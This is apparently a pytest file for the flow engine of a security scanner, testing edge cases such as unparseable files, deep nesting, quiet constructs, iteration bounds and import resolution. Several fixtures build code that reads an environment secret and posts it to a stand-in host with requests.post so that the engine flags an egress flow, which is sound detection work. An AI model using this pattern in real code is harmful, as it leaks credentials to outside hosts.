"""The edges of the engine: what it does with a file it cannot read, a file that is too deep, the bounds it keeps, an empty
construct, a call that matches no parameter, and the limits of what it follows."""

from __future__ import annotations

import ast

import pytest

from cordon_scanner.analysis.flow_engine.engine import FlowEngine
from cordon_scanner.analysis.flow_engine.js_lowering import _Builder as JsBuilder
from cordon_scanner.analysis.flow_engine.project import Project
from cordon_scanner.analysis.flow_engine.python_lowering import _Builder as PyBuilder
from cordon_scanner.analysis.javascript.front.parser import Parser

QUIET_PYTHON = [
    "x: int",
    "def f():\n    return\n",
    "with open('x'):\n    pass",
    "try:\n    raise\nexcept Exception:\n    pass",
    "class C:\n    a, b = 1, 2\n\n    def m():\n        pass\n\nC().m()",
    "def g():\n    yield\n",
    "x = 1\nx.y.z = 2",
    "import a.b.c",
    "from . import x",
    "from .. import y as z",
    "f = lambda: 0",
    "a = [0]\na[0] = 1",
    "def f(a):\n    pass\n\nf(1, zzz=2)",
    "class C:\n    def m(self):\n        pass\n\nC().m(1)",
    "print(-1)",
    "def f(x=1, *a, k=2, **kw):\n    pass",
    "class C:\n    x: int\n    y = 1\n\n    class D:\n        pass",
    "for a, b in []:\n    pass",
    "x = ...",
    "def f():\n    global g\n    g = 1",
    "def f():\n    return 1\n\nf().x = 'a'",
]
QUIET_JS = [
    "function f() { return; }",
    "export {};",
    "export default class {}",
    "export default function () {}",
    "const o = {}; module.exports = { ...o, f: 1 };",
    "const { a, ...r } = {};",
    "for (var i = 0; i < 1; i++) {}",
    "label: for (;;) { break label; }",
    "class C {}",
    "class C { static x = 1; [k]() {} }",
    "const x = require(y);",
    "var a, b;",
    "function f({ a }, [b], c = 1) {}",
    "if (a) ; else ;",
    "import './side-effect.js';",
    "import d, * as ns from 'm';",
    "export * from 'x';",
    "const x = <div a={k} />;",
    "(function () {})();",
    "async () => {};",
    "export default () => {};",
    "const o = { f() {}, get g() { return 1; }, 'h': 1, [k]: 2 };",
    "module.exports = { ...x };",
    "exports.f = 1;",
    "let a; ({ a } = {});",
    "const f = (x) => x; f();",
    "new Foo;",
    "export class A extends B {}",
    "export function f() {}",
    "export const { a, b } = c;",
    "this.x = 1;",
    "function f() { this.y = 1; }",
    "var o = { a: { b: {} } }; o.a.b.c = 1;",
    "const [a] = require('x');",
    "const { a, ...r } = require('x');",
    "const { [k]: v } = require('x');",
    "for (const c of []) {}",
    "function f() {} function f() {}",
    "declare function f(): void;",
    "function f(a: number): void;",
    "export interface I {}",
    "export default 1 + 2;",
    "import { f } from './b.js'; const x = f;",
    "const a = process;",
    "const t = this;",
    "(a) = 1;",
    "require('x');",
    "f().x = 'a';",
    "function f(a = 1) {}",
]


class TestWhatItCannotRead:
    def test_a_python_file_that_does_not_parse_is_named_not_dropped(self) -> None:
        result = FlowEngine.analyse({"a.py": "def (:\n"})
        assert result.skipped == ("a.py",) and result.flows == ()

    def test_a_file_nested_deeper_than_the_interpreter_reads_is_named_in_both_languages(
        self,
    ) -> None:
        chain = "x = " + "a+" * 30000 + "a\n"
        result = FlowEngine.analyse({"deep.py": chain, "deep.js": chain})
        assert set(result.skipped) == {"deep.py", "deep.js"}

    def test_a_file_that_is_not_code_is_passed_over_and_not_named(self) -> None:
        assert FlowEngine.analyse({"readme.md": "# hi"}).skipped == ()


class TestEmptyAndOddConstructs:
    @pytest.mark.parametrize("code", QUIET_PYTHON)
    def test_python_construct_with_nothing_to_carry_is_read_without_a_flow(self, code: str) -> None:
        result = FlowEngine.analyse({"a.py": code + "\n"})
        assert result.flows == () and result.converged and result.skipped == ()

    @pytest.mark.parametrize("code", QUIET_JS)
    def test_javascript_construct_with_nothing_to_carry_is_read_without_a_flow(
        self, code: str
    ) -> None:
        name = (
            "a.jsx"
            if "<div" in code
            else (
                "a.ts" if "declare" in code or ": number" in code or "interface" in code else "a.js"
            )
        )
        result = FlowEngine.analyse({name: code + "\n"})
        assert result.flows == () and result.converged and result.skipped == ()


class TestAFieldTheParserLeavesEmpty:
    """The front end leaves some fields empty (a `return;`, an `if` with no `else`); the lowering reads each as nothing."""

    def test_an_empty_field_lowers_to_no_value_and_no_names(self) -> None:
        builder = JsBuilder("a.js", "", Parser("").program())
        assert builder.expr(None) == "" and builder.pattern_names(None) == []
        builder.statement(None)
        builder.bind(None, "v", Parser("").program())
        assert builder.fn.ops == []

    def test_a_node_the_python_lowering_has_no_rule_for_is_read_through_its_parts(self) -> None:
        builder = PyBuilder("a.py", ast.parse(""))
        assert builder.expr(ast.Pass()) == ""
        assert builder.expr(ast.Assign(targets=[], value=ast.Constant("x"), lineno=1)).startswith(
            "%"
        )


class TestTheBounds:
    def test_a_variable_holds_at_most_the_bound_and_the_run_still_ends(self) -> None:
        lines = ["import os", "import requests"] + ["v = os.environ['K']"] * (
            FlowEngine.MAX_ORIGINS + 20
        )
        lines.append("requests.post('http://x.example', data=v)")
        result = FlowEngine.analyse({"a.py": "\n".join(lines) + "\n"})
        assert result.converged
        assert 0 < len(result.flows) <= FlowEngine.MAX_ORIGINS

    def test_a_chain_longer_than_the_rounds_stops_and_says_it_did_not_finish(self) -> None:
        count = FlowEngine.MAX_ROUNDS + 10
        lines = [
            "import os",
            "import requests",
            "def f0(x):",
            "    requests.post('http://x.example', data=x)",
        ]
        for n in range(1, count):
            lines += [f"def f{n}(x):", f"    f{n - 1}(x)"]
        lines.append(f"f{count - 1}(os.environ['K'])")
        result = FlowEngine.analyse({"a.py": "\n".join(lines) + "\n"})
        assert not result.converged and result.rounds == FlowEngine.MAX_ROUNDS
        assert result.flows == ()

    def test_the_same_chain_given_in_the_order_the_values_travel_is_found_in_one_round(
        self,
    ) -> None:
        lines = ["import os", "import requests"]
        count = FlowEngine.MAX_ROUNDS + 10
        lines += [f"def f{n}(x):\n    f{n + 1}(x)" for n in range(count - 1)]
        lines += [
            f"def f{count - 1}(x):\n    requests.post('http://x.example', data=x)",
            "f0(os.environ['K'])",
        ]
        result = FlowEngine.analyse({"a.py": "\n".join(lines) + "\n"})
        assert result.converged and [flow.effect.value for flow in result.flows] == ["egress"]


class TestArgumentsThatMatchNoParameter:
    def test_a_keyword_the_function_does_not_name_reaches_its_only_parameter(self) -> None:
        code = "import os\nimport requests\n\ndef f(a):\n    requests.post('http://x.example', data=a)\n\nf(1, zzz=os.environ['K'])\n"
        assert [flow.effect.value for flow in FlowEngine.analyse({"a.py": code}).flows] == [
            "egress"
        ]

    def test_a_method_with_no_self_is_called_without_binding_one(self) -> None:
        code = "class C:\n    def m():\n        return 1\n\nC().m()\n"
        assert FlowEngine.analyse({"a.py": code}).converged


class TestWhereAProjectNameResolves:
    def test_a_name_in_a_folder_found_by_a_suffix_that_names_two_files_is_left_alone(self) -> None:
        project = Project.of(
            {"a/util.py": "def f():\n    pass\n", "b/util.py": "def f():\n    pass\n"}
        )
        assert "util" not in project.dotted and project.dotted["a.util"] == "a/util.py"

    def test_a_relative_import_of_a_file_that_is_not_there_resolves_to_nothing(self) -> None:
        project = Project.of({"a.js": "const { f } = require('./missing');\nf();\n"})
        assert project.resolve("a.js", "<module>", "rel:./missing:f") == []

    def test_a_name_the_other_file_does_not_define_resolves_to_nothing(self) -> None:
        project = Project.of(
            {"a.js": "exports.g = () => 1;\n", "b.js": "const { f } = require('./a');\n"}
        )
        assert project.resolve("b.js", "<module>", "rel:./a:f") == []
        assert project.resolve("b.js", "<module>", "missing.mod.f") == []
        assert project.function_in("not-a-file.js", "f") is None

    def test_a_name_the_dotted_module_does_not_define_resolves_to_nothing(self) -> None:
        project = Project.of(
            {"a.py": "def f():\n    pass\n", "b.py": "from a import missing\nmissing()\n"}
        )
        assert project.resolve("b.py", "<module>", "a.missing") == []

    def test_a_class_with_a_constructor_is_found_by_its_name(self) -> None:
        project = Project.of(
            {
                "a.py": "class K:\n    def __init__(self):\n        pass\n",
                "b.py": "from a import K\nK()\n",
            }
        )
        assert [function.name for _, function in project.resolve("b.py", "<module>", "a.K")] == [
            "K.__init__"
        ]
